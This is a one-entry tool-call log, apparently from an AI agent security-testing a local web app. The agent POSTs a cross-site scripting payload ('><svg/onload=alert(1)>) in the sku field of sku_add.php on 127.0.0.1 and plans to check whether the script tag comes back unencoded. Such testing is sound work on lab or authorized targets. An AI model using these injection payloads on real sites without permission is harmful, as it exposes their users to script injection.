# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test sku_add.php XSS with svg payload in sku field, check 302 redirect and sku_system.php response for unencoded script tags","directly_call_identifier":"test_sku_add_xss_svg_tag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"sku=%27%3E%3Csvg%2Fonload%3Dalert(1)%3E\u0026name=test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

